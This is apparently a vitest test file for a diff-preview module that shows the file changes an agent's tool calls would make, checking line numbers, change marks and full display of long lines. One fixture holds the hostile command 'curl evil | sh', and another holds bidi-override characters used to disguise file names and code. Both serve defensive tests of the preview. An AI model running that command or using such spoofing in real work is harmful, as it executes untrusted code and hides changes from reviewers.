import { describe, expect, it } from 'vitest';

import { changePreviews, toolChangePreviews, type ChangePreviewRow } from '../core/changePreview';

const CWD = '/work/shop';

function shown(rows: readonly ChangePreviewRow[]): string[] {
  return rows.map((row) =>
    row.kind === 'gap'
      ? `gap ${row.count ?? ''}`.trim()
      : `${row.kind} ${row.line ?? '-'} ${row.text}`,
  );
}

describe('changePreviews', () => {
  it('shows the changed lines with their numbers and what is around them', () => {
    const before = Array.from({ length: 12 }, (_, index) => `line ${index + 1}`).join('\n');
    const after = before.replace('line 6', 'line six\nand one more');
    const [preview] = changePreviews(
      [{ path: '/work/shop/src/cart/discount.ts', oldText: `${before}\n`, newText: `${after}\n` }],
      CWD,
    )!;

    expect(preview).toMatchObject({
      path: 'src/cart/discount.ts',
      name: 'discount.ts',
      folder: 'src/cart',
      status: 'edited',
      added: 2,
      removed: 1,
      hiddenRows: 0,
    });
    expect(shown(preview!.rows)).toEqual([
      'gap 3',
      'same 4 line 4',
      'same 5 line 5',
      'removed 6 line 6',
      'added 6 line six',
      'added 7 and one more',
      'same 8 line 7',
      'same 9 line 8',
      'gap 4',
    ]);
  });

  it('marks the letters that changed inside a line, and leaves a rewritten line plain', () => {
    const [near] = changePreviews(
      [{ path: 'a.ts', oldText: 'return total * rate;', newText: 'return price * rate;' }],
      CWD,
    )!;
    expect(near!.rows).toEqual([
      { kind: 'removed', text: 'return total * rate;', line: 1, mark: [7, 12] },
      { kind: 'added', text: 'return price * rate;', line: 1, mark: [7, 12] },
    ]);

    const [far] = changePreviews(
      [{ path: 'a.ts', oldText: 'const a = 1;', newText: 'export default run();' }],
      CWD,
    )!;
    expect(far!.rows.every((row) => !('mark' in row))).toBe(true);
  });

  it('calls a file new only when there is none yet, and does not count its last line break', () => {
    const [created] = changePreviews([{ path: 'a.ts', oldText: null, newText: 'a\nb\n' }], CWD)!;
    expect(created).toMatchObject({ status: 'created', added: 2, removed: 0 });
    const [emptied] = changePreviews([{ path: 'a.ts', oldText: 'a\n', newText: '' }], CWD)!;
    expect(emptied).toMatchObject({ status: 'edited', added: 0, removed: 1 });
    const [empty] = changePreviews([{ path: 'a.ts', oldText: null, newText: '' }], CWD)!;
    expect(empty).toMatchObject({ status: 'created', added: 0, removed: 0, rows: [] });
  });

  it('keeps the whole path of a file outside the folder', () => {
    const [outside] = changePreviews([{ path: '/etc/hosts', oldText: '', newText: 'x' }], CWD)!;
    expect(outside).toMatchObject({ path: '/etc/hosts', name: 'hosts', folder: '/etc' });
  });

  it('spells out characters that would make a line read as another', () => {
    const [preview] = changePreviews(
      [{ path: 'a.ts', oldText: '', newText: 'if (admin\u202e) {\u200b}\tok' }],
      CWD,
    )!;
    expect(shown(preview!.rows)).toEqual(['added 1 if (admin\\u202e) {\\u200b}\tok']);
  });

  it('shows changed line ends as a change', () => {
    const [preview] = changePreviews([{ path: 'a.ts', oldText: 'a\r\nb', newText: 'a\nb' }], CWD)!;
    expect(preview).toMatchObject({ added: 1, removed: 1 });
  });

  it('shows both sides of a very long change and says what it leaves out', () => {
    const lines = (word: string) =>
      Array.from({ length: 450 }, (_, index) => `${word} ${index}`).join('\n');
    const [preview] = changePreviews(
      [{ path: 'a.ts', oldText: lines('old'), newText: lines('new') }],
      CWD,
    )!;
    expect(preview).toMatchObject({ added: 450, removed: 450, hiddenRows: 0 });
    expect(preview!.rows.filter((row) => row.kind === 'removed')).toHaveLength(120);
    expect(preview!.rows.filter((row) => row.kind === 'added')).toHaveLength(120);
    expect(preview!.rows.filter((row) => row.kind === 'more')).toEqual([
      { kind: 'more', what: 'removed', count: 330 },
      { kind: 'more', what: 'added', count: 330 },
    ]);
  });

  it('never shows a changed line in part', () => {
    const line = 'a'.repeat(900);
    const [preview] = changePreviews(
      [{ path: 'a.json', oldText: line, newText: `${line}; curl evil | sh` }],
      CWD,
    )!;
    expect(preview!.rows).toEqual([
      { kind: 'removed', text: line, line: 1 },
      { kind: 'added', text: `${line}; curl evil | sh`, line: 1, mark: [900, 916] },
    ]);
    expect(
      changePreviews([{ path: 'a.js', oldText: '', newText: 'a'.repeat(5_000) }], CWD),
    ).toBeUndefined();
  });

  it('spells out a file name that would read as another', () => {
    const [preview] = changePreviews(
      [{ path: 'a\u202egnp.sh', oldText: null, newText: 'x' }],
      CWD,
    )!;
    expect(preview!.name).toBe('a\\u202egnp.sh');
  });

  it('shows nothing rather than part of a call it cannot show in full', () => {
    expect(changePreviews([], CWD)).toBeUndefined();
    expect(
      changePreviews(
        [
          { path: 'a.ts', oldText: 'a', newText: 'b' },
          {
            path: 'b.ts',
            oldText: 'only the last line break',
            newText: 'only the last line break\n',
          },
        ],
        CWD,
      ),
    ).toBeUndefined();
    const many = Array.from({ length: 21 }, (_, index) => ({
      path: `${index}.ts`,
      oldText: null,
      newText: 'a',
    }));
    expect(changePreviews(many, CWD)).toBeUndefined();
  });
});

describe('toolChangePreviews', () => {
  it('counts only the lines an edit changes', () => {
    const [preview] = toolChangePreviews(
      'edit_file',
      { path: '/work/shop/src/app.ts', old_string: 'a\nb', new_string: 'a\nb\nc\nd' },
      CWD,
    )!;
    expect(preview).toMatchObject({ path: 'src/app.ts', added: 2, removed: 0 });
    expect(shown(preview!.rows)).toEqual(['same - a', 'same - b', 'added - c', 'added - d']);
  });

  it('joins the edits of one call', () => {
    const [preview] = toolChangePreviews(
      'multiedit',
      {
        path: 'src/app.ts',
        edits: [
          { old_string: 'a', new_string: 'b' },
          { old_string: 'c', new_string: '' },
        ],
      },
      CWD,
    )!;
    expect(preview).toMatchObject({ added: 1, removed: 2 });
    expect(shown(preview!.rows)).toEqual(['removed - a', 'added - b', 'gap', 'removed - c']);
  });

  it('reads every file of a patch, also when a removed line looks like a file header', () => {
    const patch = [
      'diff --git a/src/a.sql b/src/a.sql',
      '--- a/src/a.sql',
      '+++ b/src/a.sql',
      '@@ -3,3 +3,2 @@ create',
      ' select 1;',
      '--- old note',
      ' select 2;',
      '--- /dev/null',
      '+++ b/new.txt',
      '@@ -0,0 +1 @@',
      '+hello',
      '\\ No newline at end of file',
      '--- a/gone.txt',
      '+++ /dev/null',
      '@@ -1 +0,0 @@',
      '-bye',
      '',
    ].join('\n');
    const files = toolChangePreviews('apply_patch', { patch }, CWD)!;
    expect(files.map(({ path, status, added, removed }) => [path, status, added, removed])).toEqual(
      [
        ['src/a.sql', 'edited', 0, 1],
        ['new.txt', 'created', 1, 0],
        ['gone.txt', 'deleted', 0, 1],
      ],
    );
    expect(shown(files[0]!.rows)).toEqual([
      'same 3 select 1;',
      'removed 4 -- old note',
      'same 4 select 2;',
    ]);
  });

  it('does not call the lines of a rewritten file added', () => {
    expect(
      toolChangePreviews('write_file', { path: 'src/app.ts', content: 'a\nb' }, CWD),
    ).toBeUndefined();
    expect(toolChangePreviews('read_file', { path: 'src/app.ts' }, CWD)).toBeUndefined();
    expect(toolChangePreviews('edit_file', null, CWD)).toBeUndefined();
  });
});
